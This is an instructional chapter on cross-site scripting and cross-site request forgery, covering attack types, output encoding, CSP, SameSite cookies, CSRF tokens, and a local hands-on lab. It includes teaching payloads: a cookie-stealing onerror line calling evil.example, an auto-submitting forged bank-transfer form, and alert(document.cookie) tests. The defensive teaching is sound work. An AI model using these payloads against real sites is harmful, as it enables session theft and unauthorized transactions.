---
title: XSS & CSRF
slug: xss-csrf
category: auth-security
order: 11
must: true
xp: 20
summary: Two browser-side attack classes, injected scripts (XSS) and forged cross-site requests (CSRF), and the output encoding, CSP, cookie flags and tokens that stop them.
readingMinutes: 21
exercises: []
---

## TL;DR

- **XSS (Cross-Site Scripting)**: an attacker gets their JavaScript to run **in your page's origin**. From there it can read the DOM, steal data, make authenticated requests as the user, and (if tokens are readable) hijack sessions. Cause: untrusted data inserted into HTML/JS without **context-aware output encoding**.
- **CSRF (Cross-Site Request Forgery)**: an attacker's page makes the victim's browser send a **state-changing request to your site**, and the browser helpfully attaches the victim's cookies. Cause: the server trusts "the cookie is valid" as proof the user intended the request.
- Different bugs, different defenses, and **XSS defeats CSRF protection** (script on your origin can read CSRF tokens).
- XSS defenses: encode on output for the right context, use frameworks that auto-escape, sanitize rich HTML with a vetted library, a strict **Content Security Policy (CSP)**, `HttpOnly` cookies, avoid dangerous sinks (`innerHTML`, `eval`).
- CSRF defenses: `SameSite` cookies (Lax by default in modern browsers), **anti-CSRF tokens** (synchronizer or double submit), checking `Origin`/`Fetch-Metadata` headers, requiring custom headers or non-cookie auth for APIs, re-authentication for sensitive actions.
- Neither is stopped by HTTPS ([HTTPS & TLS](/chapters/https-tls)): the traffic is legitimate; the problem is whose code or intent it carries.

## Background: same-origin policy and cookies

Browsers isolate sites with the **same-origin policy**: a page from `https://a.com` cannot read responses or the DOM of `https://b.com`. An **origin** is scheme + host + port. A **site** is looser: scheme + registrable domain (`app.a.com` and `api.a.com` are same-site, different-origin).

Two facts explain both attacks:

1. **XSS breaks the isolation from the inside**: injected script *is* your origin, so it passes every same-origin check.
2. **Cookies are attached automatically by the browser** to any request to their domain, no matter which site triggered the request. The same-origin policy blocks *reading* cross-origin responses but does **not** block *sending* cross-origin requests (forms, images, `fetch` with `no-cors`). That is the CSRF gap.

## Cross-Site Scripting (XSS)

### Types

| Type | Where the payload lives | Example |
|------|-------------------------|---------|
| **Stored** | In your database, rendered to every viewer | A comment containing `<script>` shown to all readers |
| **Reflected** | In the request (URL, form) and echoed in the response | `/search?q=<script>...` rendered in "Results for ..." |
| **DOM-based** | Never touches the server; client JS reads `location`, `postMessage` or storage and writes it into the DOM | `el.innerHTML = location.hash.slice(1)` |

Stored XSS is the most dangerous (no victim interaction beyond viewing the page); reflected requires luring a victim to a crafted link; DOM-based is invisible to server-side filters.

### What the attacker can do

Run arbitrary script as the user: read page content (account data, CSRF tokens), call your API with the user's cookies, change the page (fake login form), log keystrokes, steal tokens kept in `localStorage`, and pivot to admins who view the same content. `HttpOnly` cookies cannot be read by script, but the script can still *use* the session by issuing requests, so `HttpOnly` limits damage but does not make XSS harmless.

### The vulnerable pattern

```js
// VULNERABLE: user input interpolated into HTML
app.get('/search', (req, res) => {
  res.send(`<h1>Results for ${req.query.q}</h1>`);
});
// q = <img src=x onerror="fetch('https://evil.example/c?d='+document.cookie)">
```

Because the browser parses the response as HTML, the injected `<img onerror>` runs. The input crossed from data into markup.

```mermaid
sequenceDiagram
    autonumber
    participant A as Attacker
    participant S as Your site
    participant V as Victim browser
    A->>S: POST comment: <script>send(document.body)</script>
    S->>S: store comment unescaped
    V->>S: GET /post/42
    S-->>V: HTML including the raw comment
    Note over V: Browser runs the script as origin your-site
    V->>A: stolen data / actions with the victim's session
```
*Figure: stored XSS. The page is trusted, so the injected script gets all of the page's privileges.*

### Defense 1: context-aware output encoding

The key rule: **encode data for the context it is placed in, at the moment of output.** The same value needs different encoding in different places:

| Context | Example | Required handling |
|---------|---------|-------------------|
| HTML body | `<p>{x}</p>` | HTML-encode `& < > " '` |
| HTML attribute | `<input value="{x}">` | HTML-encode and always quote the attribute |
| JavaScript string | `<script>var a = "{x}"</script>` | JavaScript-escape, or better, pass data as JSON in a `data-` attribute or `application/json` script tag |
| URL | `<a href="{x}">` | Validate the scheme (allow `https:`/`http:`, reject `javascript:`), then URL-encode parts |
| CSS | `style="color:{x}"` | Avoid; allow-list values |

```js
// Minimal HTML escape (prefer your template engine's auto-escaping)
const esc = (s) => String(s).replace(/[&<>"']/g, (c) => (
  { '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]
));
res.send(`<h1>Results for ${esc(req.query.q)}</h1>`);
```

Use frameworks that escape by default: React, Vue, Angular, Svelte, and template engines like Handlebars `{{x}}`, EJS `<%= x %>`, Nunjucks with autoescape. The danger lives in the **escape hatches**: React's `dangerouslySetInnerHTML`, Vue's `v-html`, Angular's `bypassSecurityTrust*`, EJS `<%- x %>`, Handlebars `{{{x}}}`, and any raw `innerHTML`/`document.write`.

Also beware `href`/`src` with user URLs: `javascript:alert(1)` executes on click even in auto-escaping frameworks. Validate with `new URL(x)` and allow only expected protocols.

### Defense 2: sanitize when you must accept HTML

If users can author rich text, encoding is no longer enough (you *want* some tags). Use a maintained **HTML sanitizer** with an allow-list, such as **DOMPurify** in the browser (or on the server with jsdom) or `sanitize-html`, and sanitize at output time or store the sanitized form with the policy version. Do not write regex sanitizers. Better alternatives: accept Markdown and render it with an HTML-safe renderer, or use a structured format.

```js
import DOMPurify from 'dompurify';
el.innerHTML = DOMPurify.sanitize(userHtml); // allow-list of tags and attributes
```

Browsers also ship the Trusted Types API (`require-trusted-types-for 'script'` in CSP), which forces dangerous DOM sinks to accept only sanitized values, a strong guard against DOM XSS in large codebases.

### Defense 3: Content Security Policy (CSP)

CSP is a response header that tells the browser which sources of script, style and other resources are allowed. It is **defense in depth**: even if an injection slips through, inline or foreign scripts are blocked.

```
Content-Security-Policy:
  default-src 'self';
  script-src 'self' 'nonce-r4nd0m123' 'strict-dynamic';
  object-src 'none';
  base-uri 'none';
  frame-ancestors 'none';
  form-action 'self'
```

- Avoid `'unsafe-inline'` and `'unsafe-eval'` for scripts: they remove most of the benefit.
- A **nonce** (fresh random value per response) or hash on each legitimate `<script>` lets your inline scripts run while injected ones, lacking the nonce, are blocked.
- `frame-ancestors` also prevents clickjacking; `form-action` limits where forms can post.
- Roll out with `Content-Security-Policy-Report-Only` and a `report-to` endpoint first.

### Defense 4: cookie and token hygiene

- Session cookies: `HttpOnly` (script cannot read), `Secure` (HTTPS only), `SameSite=Lax` or `Strict`. Storing access tokens in `localStorage` makes any XSS a full account takeover; this is a central trade-off in [Session vs JWT Authentication](/chapters/session-vs-jwt).
- Avoid sensitive data in the DOM that script need not read.
- Set `X-Content-Type-Options: nosniff` and the correct `Content-Type` so uploads and JSON are never sniffed into HTML. Serve user-uploaded files from a separate domain.

```js
// Express: sensible defaults with the helmet middleware
const helmet = require('helmet');
app.use(helmet({
  contentSecurityPolicy: { directives: { defaultSrc: ["'self'"], objectSrc: ["'none'"], frameAncestors: ["'none'"] } },
}));
app.use(session({ cookie: { httpOnly: true, secure: true, sameSite: 'lax' }, /* ... */ }));
```

## Cross-Site Request Forgery (CSRF)

### How it works

The victim is logged in to `bank.example` (session cookie in the browser). They visit `evil.example`, which contains an auto-submitting form:

```html
<!-- on evil.example -->
<form action="https://bank.example/transfer" method="POST" id="f">
  <input type="hidden" name="to" value="attacker">
  <input type="hidden" name="amount" value="10000">
</form>
<script>document.getElementById('f').submit()</script>
```

The browser sends the POST to the bank **with the bank's cookie attached**. The bank sees a valid session and performs the transfer. The attacker never sees the response or the cookie; they only need the request to have an effect.

```mermaid
sequenceDiagram
    autonumber
    participant V as Victim browser
    participant E as evil.example
    participant B as bank.example
    V->>B: Login, receives session cookie
    V->>E: Visits attacker page
    E-->>V: Page with hidden auto-submit form to bank.example
    V->>B: POST /transfer (browser attaches the session cookie)
    B->>B: Cookie valid, so request treated as intentional
    B-->>V: 200 OK, money moved
    Note over B: Fix: require a secret the attacker's page cannot know or a same-site signal
```
*Figure: CSRF abuses ambient authority. The browser, not the user, adds the credential.*

Preconditions: the action is reachable by a predictable request, authentication is by cookie (or other ambient credential like HTTP Basic or client certs), and nothing in the request is unguessable by the attacker. APIs that authenticate with an `Authorization: Bearer` header set by JavaScript are not vulnerable to classic CSRF, because the browser does not add that header automatically (they trade this for XSS exposure if the token is in `localStorage`).

State changes on `GET` make it worse: `<img src="https://bank.example/delete?id=1">` fires with no form at all. Follow [HTTP Methods & Status Codes](/chapters/http-methods-status-codes): `GET` must be safe.

### Defense 1: SameSite cookies

`SameSite` controls whether the browser attaches the cookie on cross-site requests:

| Value | Cross-site subrequests (forms POST, fetch, img) | Top-level navigation via link (GET) |
|-------|-------------------------------------------------|-------------------------------------|
| `Strict` | Not sent | Not sent |
| `Lax` | Not sent | Sent (safe methods only) |
| `None` (requires `Secure`) | Sent | Sent |

Modern browsers treat cookies with no `SameSite` attribute as `Lax`, which blocks the classic POST-form attack. Still: set it explicitly, because Lax-by-default has exceptions (a short grace window for newly set cookies in Chrome, older browsers), GET requests that change state still pass, and **same-site is not same-origin**: a vulnerable sibling subdomain (`blog.example.com`) can attack `app.example.com`. Use `Strict` for highly sensitive cookies if the UX allows it.

### Defense 2: anti-CSRF tokens

Include an unpredictable token in every state-changing request, which the server validates. The attacker's page cannot read it (same-origin policy) and so cannot forge a valid request.

```mermaid
flowchart TD
    A[Server renders form or page] --> B["Includes per-session random CSRF token"]
    B --> C[Client submits request with cookie AND token in header or hidden field]
    C --> D{"Token present and equals the one tied to the session?"}
    D -->|yes| E[Process request]
    D -->|no| F[Reject with 403]
    G["Attacker page: can cause cookie to be sent, cannot read or guess the token"] -.-> F
```
*Figure: the cookie is ambient; the token is not, so only your own pages can supply both.*

- **Synchronizer token**: store the token in the server-side session and compare. Strongest and simplest where you have sessions.
- **Double-submit cookie**: send the token both in a cookie and in a header or form field; the server checks they match. Stateless, but should be **signed or bound to the session** (HMAC with a secret) so a subdomain or injected cookie cannot set an attacker-chosen pair.
- SPAs: read the token from a cookie or endpoint and send it in a custom header (`X-CSRF-Token`). Custom headers also force a CORS preflight for cross-origin requests, which your CORS policy will reject.

```js
const crypto = require('node:crypto');

function issueToken(session) {
  session.csrf ??= crypto.randomBytes(32).toString('hex');
  return session.csrf;
}

function csrfGuard(req, res, next) {
  if (['GET', 'HEAD', 'OPTIONS'].includes(req.method)) return next();
  const sent = Buffer.from(String(req.get('x-csrf-token') ?? ''));
  const real = Buffer.from(String(req.session?.csrf ?? ''));
  if (sent.length === 0 || sent.length !== real.length || !crypto.timingSafeEqual(sent, real)) {
    return res.status(403).json({ error: 'invalid csrf token' });
  }
  next();
}
```

Well-tested middleware exists (Django and Rails build it in; for Express, avoid the deprecated `csurf` package and use a maintained alternative such as `csrf-csrf` or `lusca`).

### Defense 3: verify where the request came from

- **`Origin` header**: browsers send it on cross-origin and on POST requests. Reject state-changing requests whose `Origin` (or, as fallback, `Referer`) is not your own. It cannot be set by the attacker's page script.
- **Fetch Metadata**: `Sec-Fetch-Site: cross-site` marks cross-site requests; a resource policy that rejects cross-site state-changing requests is a strong, simple defense in modern browsers.
- **Custom header requirement** for JSON APIs (`Content-Type: application/json` and a custom header), combined with strict CORS (never `Access-Control-Allow-Origin: *` with credentials, and never reflect arbitrary origins). A forgiving CORS config can hand attackers a way to read responses, which is worse than CSRF.

### Defense 4: other layers

- Re-authenticate (password, MFA) or use confirmation for sensitive actions (payment, email change, password change).
- Use short sessions and log out idle users.
- Never change state on GET.
- **Login CSRF**: also protect the login form, so attackers cannot sign victims into the attacker's account.

## XSS and CSRF together

| | XSS | CSRF |
|--|-----|------|
| Attacker runs code | In your origin | In their own origin |
| Abuses | The user's trust in your site | Your site's trust in the browser's cookies |
| Can read responses | Yes | No |
| Stopped by SameSite | No | Largely |
| Stopped by CSRF tokens | No: script reads the token | Yes |
| Stopped by CSP | Mostly (mitigates) | No |
| Stopped by output encoding | Yes | No |

Fix XSS first, since any XSS bypasses all CSRF defenses. A related issue is **clickjacking** (framing your site invisibly): defend with `frame-ancestors` (or `X-Frame-Options`).

## Real-world examples

- **Samy worm (MySpace, 2005)**: stored XSS in profile pages spread to over a million profiles within hours, as each viewer's profile copied the payload. The canonical self-propagating XSS.
- **British Airways (2018)**: attackers modified a script served from the airline's site (a Magecart-style injection) that skimmed card details from the payment page for about 380,000 transactions. CSP, Subresource Integrity (SRI) and limiting third-party scripts target exactly this risk.
- **Twitter (2010, onMouseOver worm)**: a DOM/stored XSS in tweet rendering made tweets propagate when users hovered over them.
- **Router and web-admin CSRF**: many home-router admin panels have been hijacked (DNS settings changed) by simply visiting a malicious page because they relied on cookies or IP trust without tokens.
- **Framework defaults**: Django, Rails and Laravel ship CSRF middleware enabled by default, and React/Angular escape by default, which is why most modern XSS and CSRF bugs appear in escape hatches and custom code.
- **Google** runs strict nonce-based CSP and Trusted Types on major properties to eliminate whole classes of DOM XSS.

## Trade-offs

| Decision | Benefit | Cost |
|----------|---------|------|
| Session cookie (`HttpOnly`) vs token in `localStorage` | Cookie: immune to token theft by XSS, but needs CSRF defense | Storage token: immune to CSRF, but fully exposed to XSS |
| `SameSite=Strict` vs `Lax` | Strict blocks more | Strict breaks login-via-link flows (the first navigation arrives without the cookie) |
| Strict CSP with nonces | Blocks most injected script | Needs per-request nonces, refactoring of inline scripts and third-party tags |
| Synchronizer vs double-submit token | Synchronizer: simple and strong | Double-submit: stateless, but needs signing to be safe; synchronizer needs server state |
| Rich-text input | Better UX | Sanitizer maintenance and bypass risk; Markdown is safer |
| Strict CORS and preflight | Blocks cross-origin API calls | Extra preflight latency and configuration |
| Third-party scripts (analytics, ads) | Features and revenue | Each one is full XSS-level trust; use SRI, sandboxed iframes and CSP |

## Common pitfalls

1. **Encoding on input instead of on output.** Data stored HTML-escaped gets double-escaped elsewhere and still breaks in other contexts (JS, URLs). Store raw, encode at the sink for the context.
2. **Using the wrong encoding for the context**, such as HTML-escaping inside a `<script>` block or an unquoted attribute.
3. **`innerHTML`, `v-html`, `dangerouslySetInnerHTML`, `<%-`** with unsanitized input.
4. **`javascript:` and `data:` URLs** accepted in user-supplied links.
5. **Regex-based sanitizing** or tag blacklists (bypassed by case, encoding and nesting tricks).
6. **A CSP with `unsafe-inline` and wildcard hosts**, giving a false sense of security.
7. **Relying on `HttpOnly`** as the whole XSS defense. The attacker can still act as the user.
8. **State-changing GET endpoints**, or CSRF tokens only on some forms.
9. **CSRF tokens in the URL**, which leak via logs and the Referer header.
10. **Token not tied to the session**, or reused forever, or compared with plain `===`.
11. **Reflective CORS**: echoing the request `Origin` back with `Allow-Credentials: true`.
12. **Assuming JSON APIs are immune** while accepting `text/plain` or form bodies that the framework parses, or leaving cookie-based auth plus a permissive CORS.
13. **Skipping login and logout CSRF**, and **ignoring subdomain trust** (cookies set for `.example.com`).
14. **Trusting a framework fully**: custom `href` building, markdown renderers with raw HTML enabled, and SVG uploads can all reintroduce XSS.

## Interview questions

### Q: What is the difference between XSS and CSRF?

XSS injects attacker script into a page of your origin, so the script runs with the user's privileges and can read data and act freely. CSRF doesn't run code on your site; the attacker's page makes the browser send a forged request, and the browser attaches the user's cookies. XSS exploits the user's trust in the site; CSRF exploits the site's trust in the browser. XSS is more powerful and defeats CSRF defenses.

### Q: How do you prevent XSS?

Encode output for the correct context (HTML body, attribute, JS, URL), rely on auto-escaping template engines and frameworks, avoid dangerous sinks (`innerHTML`, `eval`), sanitize any allowed HTML with a vetted allow-list library (DOMPurify), validate URL schemes, add a strict nonce-based CSP and Trusted Types as defense in depth, and set `HttpOnly`, `Secure` and `SameSite` on cookies.

### Q: What are stored, reflected and DOM-based XSS?

Stored: the payload is persisted (comment, profile) and served to many users. Reflected: the payload is in the request and echoed back in the response, requiring a crafted link. DOM-based: client-side JavaScript writes attacker-controlled data (URL hash, `postMessage`) into a dangerous sink, so the server never sees it.

### Q: How does CSP help and what are its limits?

CSP restricts which scripts can execute (and other resource loads), so even if HTML injection occurs, inline scripts without a nonce and scripts from unlisted hosts are blocked. Limits: it is a mitigation, not a fix for the injection; a loose policy (`unsafe-inline`, broad hosts, JSONP endpoints) can be bypassed; it does not stop attacks that do not need script (HTML injection of forms, data exfiltration through allowed channels), and it takes effort to deploy.

### Q: How do SameSite cookies prevent CSRF, and when are they not enough?

With `Lax` or `Strict` the browser does not send the cookie on cross-site POST forms, fetches or image loads, which removes the typical attack. Not enough when: older browsers lack support; state changes happen on GET (Lax sends cookies on top-level GET navigations); an attacker controls a same-site sibling subdomain; or the cookie is `SameSite=None` for legitimate cross-site use. So keep tokens or Origin checks as a second layer for sensitive actions.

### Q: Explain the synchronizer token pattern versus double-submit cookie.

Synchronizer: the server generates a random token per session, stores it server-side, embeds it in forms or exposes it to the SPA, and compares the submitted value. Double-submit: the token is set in a cookie and also sent in a header or body; the server only checks they match, needing no server state. Plain double-submit is weak if an attacker can set cookies (for example from a subdomain), so sign the token or bind it to the session with an HMAC.

### Q: Does using JWTs in the Authorization header eliminate CSRF?

It removes classic CSRF, because the browser does not attach that header on cross-site requests; there is no ambient credential. But it moves the risk: tokens kept in `localStorage` or JS memory are readable by XSS. A common compromise is an `HttpOnly`, `Secure`, `SameSite` cookie for the (refresh) token plus CSRF protection. See [Refresh Tokens](/chapters/refresh-tokens).

### Q: How would you review a codebase for XSS?

Find every sink where data enters HTML or JS: template raw-output syntax, `innerHTML`, `v-html`, `dangerouslySetInnerHTML`, `document.write`, `eval`, `setTimeout(string)`, `href`/`src` assigned from user data, server-rendered JSON embedded in scripts, and Markdown or rich-text renderers. Trace each source (query, body, storage, third-party API) to the sink, verify the right encoding or sanitizer, and check CSP and Trusted Types, with automated tooling (Semgrep, ESLint plugins) plus tests with payloads.

### Q: Why is a CORS misconfiguration dangerous?

CORS relaxes the same-origin read restrictions. If a server reflects any `Origin` and sets `Access-Control-Allow-Credentials: true`, a malicious site can make credentialed requests and **read** the responses, which is stronger than CSRF. Allow-list exact origins, and never combine wildcards with credentials.

### Q: A user posts `<script>alert(1)</script>` in a comment and your React app shows it as text. Is the site safe from XSS?

That one path is safe because React escapes interpolated strings. It is not proof for the whole app: check uses of `dangerouslySetInnerHTML`, user-controlled `href` values (`javascript:`), server-rendered HTML, markdown rendering with raw HTML, SVG or HTML uploads, and third-party scripts. Add CSP as a backstop.

## Further reading

- OWASP Cheat Sheet Series: "Cross Site Scripting Prevention", "DOM based XSS Prevention", "Content Security Policy", "Cross-Site Request Forgery Prevention".
- MDN Web Docs: "Content Security Policy (CSP)", "Set-Cookie: SameSite", "Same-origin policy", "Fetch Metadata".
- PortSwigger Web Security Academy: XSS and CSRF labs.
- web.dev, "Trusted Types" and "Strict CSP" guides; RFC 6265bis (cookies, SameSite).
- Helmet.js documentation for Express security headers.

## Hands-on practice

You will build two tiny pages on separate local origins: a vulnerable guestbook to exploit with stored XSS and then fix with output escaping and a CSP, and a cookie-authenticated transfer endpoint to attack with a forged cross-site form and then protect with SameSite and a CSRF token.

### Setup

Node.js 24 only (built-ins `node:http`, `node:crypto`, `fetch`); no packages needed.

```bash
node --version   # v24.x
mkdir lab && cd lab
```

### Steps

1. Create `bank.js` on port 3000 with `POST /login` setting a session cookie, `GET /` that renders a guestbook by inserting stored comments into HTML without escaping, and `POST /comment`.
2. Post the comment `<img src=x onerror="alert(document.cookie)">`, reload `/`, and see it run. Make the cookie `HttpOnly` and confirm `document.cookie` no longer shows it.
3. Fix XSS: write an `escapeHtml` function for `& < > " '` and use it for every output. Add the header `Content-Security-Policy: default-src 'self'; script-src 'self'` and re-test.
4. Add `POST /transfer` that moves money based only on the session cookie and the form body.
5. Create `evil.js` on port 4000 serving a page with an auto-submitting `<form method="POST" action="http://localhost:3000/transfer">`. Log in on port 3000, then open port 4000 and watch the transfer happen (the cookie is sent because `localhost` ports are same-site; set the cookie without `SameSite` to reproduce).
6. Defend: set the cookie `SameSite=Lax` or `Strict` and add a per-session CSRF token checked from a hidden form field. Check the `Origin` header too. Re-run the attack.

### Done when

- [ ] The stored XSS payload executes before the fix and renders as inert text after.
- [ ] With `HttpOnly`, `document.cookie` does not reveal the session.
- [ ] The forged cross-site form changes state before the defense and is rejected after.
- [ ] You can explain why `localhost:4000` and `localhost:3000` are same-site but different origins.

### Stretch

- Verify the CSP blocks inline scripts and read the violation in DevTools.
- Replace the token check with a double-submit cookie and compare.
